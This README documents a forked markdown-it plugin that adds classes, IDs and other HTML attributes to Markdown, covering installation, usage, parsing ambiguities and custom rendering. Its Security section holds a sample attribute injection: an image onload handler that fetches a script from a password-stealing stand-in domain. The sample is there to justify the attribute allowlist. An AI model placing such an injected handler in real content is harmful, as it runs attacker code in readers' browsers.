# @peaceroad/markdown-it-attrs

Add classes, IDs and other HTML attributes to Markdown with `{.class #id key="value"}`.

This fork of [arve0/markdown-it-attrs](https://github.com/arve0/markdown-it-attrs) is based on version 5.0.1. It fixes attribute placement in nested lists, preserves text around attribute groups and handles delimiters inside quoted values. See [Ambiguity](#ambiguity) for examples of which element receives each group.

## Contents

- [Examples](#examples)
- [Install](#install)
- [Usage](#usage)
- [Browser](#browser)
- [Security](#security)
- [Error handling](#error-handling)
- [Limitations](#limitations)
- [Ambiguity](#ambiguity)
- [Custom rendering](#custom-rendering)
- [Custom blocks](#custom-blocks)
- [Custom delimiters](#custom-delimiters)
- [Development](#development)
- [License](#license)

## Examples
Example input:
```md
# header {.style-me}
paragraph {data-toggle=modal}
```

Output:
```html
<h1 class="style-me">header</h1>
<p data-toggle="modal">paragraph</p>
```

Works with inline elements too:
```md
paragraph *style me*{.red} more text
```

Output:
```html
<p>paragraph <em class="red">style me</em> more text</p>
```

And fenced code blocks:
<pre><code>
```python {data=asdf}
nums = [x for x in range(10)]
```
</code></pre>

Output:
```html
<pre data="asdf"><code class="language-python">nums = [x for x in range(10)]
</code></pre>
```

You can use `..` as a short-hand for `css-module=`:

```md
Use the css-module green on this paragraph. {..green}
```

Output:
```html
<p css-module="green">Use the css-module green on this paragraph.</p>
```

Also works with spans, in combination with the [markdown-it-bracketed-spans](https://github.com/mb21/markdown-it-bracketed-spans) plugin (to be installed and loaded as such then):

```md
paragraph with [a style me span]{.red}
```

Output:
```html
<p>paragraph with <span class="red">a style me span</span></p>
```

## Install

Install the plugin alongside its peer dependency, `markdown-it`. For a registry install, specify the prerelease version explicitly.

```sh
npm install markdown-it@15.2.0 @peaceroad/markdown-it-attrs@5.0.1-p7d.1
```

To try a [locally packed build](#development) in another project, point npm at the archive.

```sh
npm install markdown-it@15.2.0 ./peaceroad-markdown-it-attrs-5.0.1-p7d.1.tgz
```

## Usage

```js
const MarkdownIt = require('markdown-it');
const markdownItAttrs = require('@peaceroad/markdown-it-attrs');

const md = new MarkdownIt().use(markdownItAttrs);
console.log(md.render('# Heading {.green #intro}'));
```

```html
<h1 class="green" id="intro">Heading</h1>
```

With ES modules, use default imports.

```js
import MarkdownIt from 'markdown-it';
import markdownItAttrs from '@peaceroad/markdown-it-attrs';

const md = new MarkdownIt().use(markdownItAttrs);
```

The package includes TypeScript declarations for both module formats. They use import attributes and are tested with TypeScript 6.0.3.

## Browser

For a page that uses script tags, copy `dist/browser/markdown-it.umd.min.js` from `markdown-it` 15.2.0 and `markdown-it-attrs.browser.js` from this package next to your HTML file. Load the parser first. The plugin exposes `window.markdownItAttrs`.

```html
<script src="./markdown-it.umd.min.js"></script>
<script src="./markdown-it-attrs.browser.js"></script>
<script>
  const md = window.markdownit().use(window.markdownItAttrs);
  console.log(md.render('# Heading {.green #intro}'));
</script>
```

## Security
A user may insert rogue attributes like this:
```js
![](img.png){onload=fetch('https://imstealingyourpasswords.com/script.js').then(...)}
```

For untrusted Markdown, limit the allowed attribute names.

```js
md.use(markdownItAttrs, {
  allowedAttributes: ['id', 'class', /^regex.*$/]
});
```

This example allows `id`, `class` and names beginning with `regex`.

```md
text {#red .green regex=allowed onclick=alert('hello')}
```

Output:
```html
<p id="red" class="green" regex="allowed">text</p>
```

## Error handling

By default, if a pattern transform throws an error, the error is logged with `console.error`
and rendering continues with a best-effort result. Pass `errorHandler` to change this behavior:

```js
md.use(markdownItAttrs, {
  errorHandler: (error, patternName) => {
    throw error;
  }
});
```

If it throws the error like above, the error propagates out of `md.render()` / `md.renderInline()`,
otherwise rendering continues as normal.

## Limitations
The plugin relies on inline parsing in markdown-it, which means some
special cases are not possible to fix. Like using `_` outside and inside
attributes:

```md
_i want [all of this](/link){target="_blank"} to be italics_
```

Above example will render to:
```html
<p>_i want <a href="/link">all of this</a>{target=&quot;<em>blank&quot;} to be italics</em></p>
```

...which is probably not what you wanted. Of course, you could use `*` for
italics to solve this parsing issue:

```md
*i want [all of this](/link){target="_blank"} to be italics*
```

Output:
```html
<p><em>i want <a href="/link" target="_blank">all of this</a> to be italics</em></p>
```

## Ambiguity
When several groups in a paragraph target the same block, only the final group supplies attributes. Earlier groups remain visible as text, even when the final group is on a separate line. To apply several classes, put them in one group, such as `{.one .two}`.

```md
{.one}
{.two}

body {.one #first}
{.two #last}
```

```html
<p class="two">{.one}</p>
<p class="two" id="last">body {.one #first}</p>
```

Groups targeting different elements still apply separately. For example, `- item {.item}` followed by `{.list}` on the next line styles the `<li>` and its `<ul>` respectively.

An attribute group immediately after an inline element applies to that element.

```md
- list item **bold**{.red}
```

Output:
```html
<ul>
<li>list item <strong class="red">bold</strong></li>
</ul>
```

If you need the class to apply to the list item instead, use a space:
```md
- list item **bold** {.red}
```

Output:
```html
<ul>
<li class="red">list item <strong>bold</strong></li>
</ul>
```

If you need the class to apply to the `<ul>` element, use a new line:
```md
- list item **bold**
{.red}
```

Output:
```html
<ul class="red">
<li>list item <strong>bold</strong></li>
</ul>
```

An attribute line immediately after a list item applies to the `<ul>` or `<ol>` containing that item. After a nested item, it applies to the child list. After another item at the parent level, it applies to the parent list. To target the outer list directly after the last nested item, leave a blank line before the attributes.
```md
- item
  - nested item {.a}
{.b}

{.c}
```

Output:
```html
<ul class="c">
  <li>item
    <ul class="b">
      <li class="a">nested item</li>
    </ul>
  </li>
</ul>
```

For a table, leave one blank line and put the attribute group on a line of its own. If the following paragraph spans multiple lines, the usual paragraph rules apply.

```md
header1 | header2
------- | -------
column1 | column2

{.special}
```

Output:
```html
<table class="special">
  <thead>
    <tr>
      <th>header1</th>
      <th>header2</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>column1</td>
      <td>column2</td>
    </tr>
  </tbody>
</table>
```

Use `rowspan` and `colspan` to merge table cells.

```md
| A                       | B   | C   | D                |
| ----------------------- | --- | --- | ---------------- |
| 1                       | 11  | 111 | 1111 {rowspan=3} |
| 2 {colspan=2 rowspan=2} | 22  | 222 | 2222             |
| 3                       | 33  | 333 | 3333             |

{border=1}
```

Output:
```html
<table border="1">
  <thead>
    <tr>
      <th>A</th>
      <th>B</th>
      <th>C</th>
      <th>D</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>1</td>
      <td>11</td>
      <td>111</td>
      <td rowspan="3">1111</td>
    </tr>
    <tr>
      <td colspan="2" rowspan="2">2</td>
      <td>22</td>
    </tr>
    <tr>
      <td>3</td>
    </tr>
  </tbody>
</table>
```

If you need finer control, [decorate](https://github.com/rstacruz/markdown-it-decorate) might help you.

## Custom rendering
By default, fenced code block attributes are rendered on `<pre>`.

If you prefer markdown-it's default behavior (attributes on `<code>`), opt out:

```js
const MarkdownIt = require('markdown-it');
const md = new MarkdownIt();
const markdownItAttrs = require('@peaceroad/markdown-it-attrs');

md.use(markdownItAttrs, {
  fenceAttrsOnPre: false
});
```

If you need fully custom output, define your own `fence` renderer. The plugin
will not override an existing custom `fence` renderer.

```js
const MarkdownIt = require('markdown-it');
const md = new MarkdownIt();
const markdownItAttrs = require('@peaceroad/markdown-it-attrs');

md.renderer.rules.fence = function (tokens, idx, options, env, slf) {
  const token = tokens[idx];
  const info = token.info ? token.info.trim() : '';
  const langName = info ? info.split(/\s+/g)[0] : '';
  const langClass = langName ? ' class="' + options.langPrefix + langName + '"' : '';
  const content = md.utils.escapeHtml(token.content);

  return '<pre' + slf.renderAttrs(token) + '><code' + langClass + '>'
    + content
    + '</code></pre>\n';
};

md.use(markdownItAttrs);

const src = [
  '',
  '```js {.abcd}',
  'var a = 1;',
  '```'
].join('\n');

console.log(md.render(src));
```

Output:
```html
<pre class="abcd"><code class="language-js">var a = 1;
</code></pre>
```

Read more about [custom rendering at markdown-it](https://github.com/markdown-it/markdown-it/blob/master/docs/architecture.md#renderer).

## Custom blocks

For block tokens, the plugin reads an attribute group at the end of `token.info`. If your plugin supplies a custom renderer, use `slf.renderAttrs(token)` to include those attributes in the opening tag.

## Custom delimiters

To use different delimiters than the default, add configuration for `leftDelimiter` and `rightDelimiter`:

```js
md.use(markdownItAttrs, {
  leftDelimiter: '[',
  rightDelimiter: ']'
});
```

Which will render

```md
# title [.large]
```

as

```html
<h1 class="large">title</h1>
```

## Development

The `p7d` branch holds fixes for upstream review. Use `package-p7d` to build and test the scoped package.

```sh
npm ci
npm test
npm pack
```

`npm test` runs ESLint, the TypeScript checks and the conversion tests. The tests use markdown-it 15.2.0 and the development dependency `@peaceroad/markdown-it-multimd-table` for headerless tables. Use `replaceDelimiters` in the test suite to exercise `{}`, `[]` and `[[]]`.

`npm pack` rebuilds the browser script and creates a local archive. To rebuild the script alone, run `npm run browser`.

## License

MIT © [Arve Seljebu](https://arve0.github.io/). See [LICENSE](./LICENSE).
